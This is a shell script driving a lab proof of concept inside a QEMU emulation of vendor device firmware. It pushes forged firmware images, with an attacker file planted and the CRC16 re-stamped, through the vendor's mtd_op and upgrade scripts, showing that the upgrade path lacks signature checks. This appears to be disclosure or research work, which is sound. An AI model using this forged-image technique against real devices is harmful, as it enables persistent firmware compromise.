#!/bin/sh
# Guest-side driver for the B15-24 PoC (runs on ttyS1). Vendor binaries/scripts are not modified.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
exec >/dev/ttyS1 2>&1
echo "[LAB] B15-24 PoC monitor; uptime $(cat /proc/uptime)"
echo "" > /proc/sys/kernel/modprobe
/sbin/insmod /lib/modules/4.19.0-21-4kc-malta/mii.ko
/sbin/insmod /lib/modules/4.19.0-21-4kc-malta/pcnet32.ko
sleep 2
ifconfig lo up
ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
# compat (lab only): vendor S05 builds system users from NVRAM, absent under the substitute kernel
n=0
while [ ! -S /var/run/ubus/ubus.sock ] && [ "$n" -lt 60 ]; do sleep 1; n=$((n+1)); done
[ -e /etc/passwd ] || echo 'root:!:0:0:Lab:/:/bin/false' > /etc/passwd
[ -e /etc/group ] || echo 'root:x:0:' > /etc/group
n=0
while [ ! -e /lab/done ] && [ "$n" -lt 170 ]; do
	sleep 1; n=$((n+1))
	ifconfig eth0 | grep -q 10.0.2.15 || ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
done
echo "[LAB] rcS returned marker: $([ -e /lab/done ] && echo yes || echo no); uptime $(cat /proc/uptime)"
echo "[LAB] uname: $(uname -srm)"
echo "[LAB] dev_manage: sw_version=$(dev_manage stat_get sw_version) hw_device=$(dev_manage stat_get hw_device) product_id=$(dev_manage stat_get product_id) has_image_signing='$(dev_manage stat_get has_image_signing)'"
echo "[LAB] upgrade_result before tests: '$(dev_manage stat_get upgrade_result)'"
echo "[LAB] flash devices in this VM: /proc/mtd=$([ -e /proc/mtd ] && echo present || echo absent) /dev/upgradedev=$([ -e /dev/upgradedev ] && echo present || echo absent)"
echo "[LAB] attacker file etc_ro/rc.d/S97lab_marker inside the VM's vendor rootfs: $([ -e /etc_ro/rc.d/S97lab_marker ] && echo present || echo absent) (expected: absent)"
# --- lab stand-in for the device-manager driver (devmanage_test.ko cannot load on the 4.19 kernel) ---
cp /lab/devmgr_shim.so /tmp/devmgr_shim.so
export LD_PRELOAD=/tmp/devmgr_shim.so
echo "[LAB] LD_PRELOAD=/tmp/devmgr_shim.so exported for the vendor processes started below (status store only)"
echo "[LAB] syslog daemon pid: '$(pidof syslog)' ; /dev/log: $(ls -la /dev/log 2>&1)"
echo "[LAB] dev_manage: sw_version=$(dev_manage stat_get sw_version 2>/dev/null) hw_device=$(dev_manage stat_get hw_device 2>/dev/null) product_id=$(dev_manage stat_get product_id 2>/dev/null) loader_ver=$(dev_manage stat_get loader_ver 2>/dev/null) has_image_signing='$(dev_manage stat_get has_image_signing 2>/dev/null)'"
# fetch <name>: download over HTTP from the lab server (10.0.2.2 = host side of the QEMU user network)
fetch() {
	echo "\$ curl -L -o /tmp/$1 http://10.0.2.2:8000/$1"
	curl -L -s -m 180 -o "/tmp/$1" "http://10.0.2.2:8000/$1"
	echo "curl exit code: $? ; size: $(ls -l /tmp/$1 | awk '{print $5}') ; md5sum: $(md5sum /tmp/$1 | awk '{print $1}')"
}
run_case() {
	echo ""
	echo "##### CASE $1: $2"
	fetch "$3"
	echo "\$ dd if=/tmp/$3 bs=1 count=37 2>/dev/null | tr '\\0' ' '"
	dd if="/tmp/$3" bs=1 count=37 2>/dev/null | tr '\000' ' '; echo
	echo "\$ mtd_op -w -t firmware -f /tmp/$3"
	dev_manage stat_set upgrade_result
	mtd_op -w -t firmware -f "/tmp/$3"
	echo "mtd_op exit code: $?"
	echo "\$ dev_manage stat_get upgrade_result"
	dev_manage stat_get upgrade_result 2>/dev/null
	echo "--- status store file /tmp/.lab_devmgr_store:"
	cat /tmp/.lab_devmgr_store
	echo "##### END CASE $1"
}
run_case 1 "vendor image, unmodified (baseline)" orig.bin
echo "\$ rm /tmp/orig.bin"; rm -f /tmp/orig.bin
run_case 2 "forged image: rebuilt rootfs with attacker file etc_ro/rc.d/S97lab_marker, header CRC16 re-stamped" forged.bin
run_case 3 "forged body but stale vendor header CRC16 (0x957b) - the only content check" forged_nocrc.bin
echo "\$ rm /tmp/forged_nocrc.bin"; rm -f /tmp/forged_nocrc.bin
run_case 4 "vendor image with magic=00000000" badmagic.bin
echo "\$ rm /tmp/badmagic.bin"; rm -f /tmp/badmagic.bin
echo ""
echo "##### CASE 5: vendor script chain, as goahead runs it after an upload of /tmp/forged.bin"
dev_manage stat_set goahead_firmware_download_process_end true
echo "\$ upgrade_file_check.sh goahead /tmp/forged.bin"
upgrade_file_check.sh goahead /tmp/forged.bin
sleep 3
echo "upgrade_file_check_status=$(dev_manage stat_get upgrade_file_check_status) goahead_upgrade_display=$(dev_manage stat_get goahead_upgrade_display) upgrade_tpye=$(dev_manage stat_get upgrade_tpye) upgrade_file_check_results='$(dev_manage stat_get upgrade_file_check_results)'"
echo "[LAB] poc finished"
[ -e /var/updateprocess ] || echo -n > /var/updateprocess
echo "[LAB] /var/updateprocess present (empty): $([ -e /var/updateprocess ] && echo yes || echo no) - mtd_op update_start() fopen()s it"
echo "\$ upgrade_firmware.sh goahead /tmp/forged.bin"
upgrade_firmware.sh goahead /tmp/forged.bin
echo "upgrade_firmware.sh exit code: $?"
echo "/var/updateprocess: $(cat /var/updateprocess 2>/dev/null)"
echo "[LAB] chain finished"
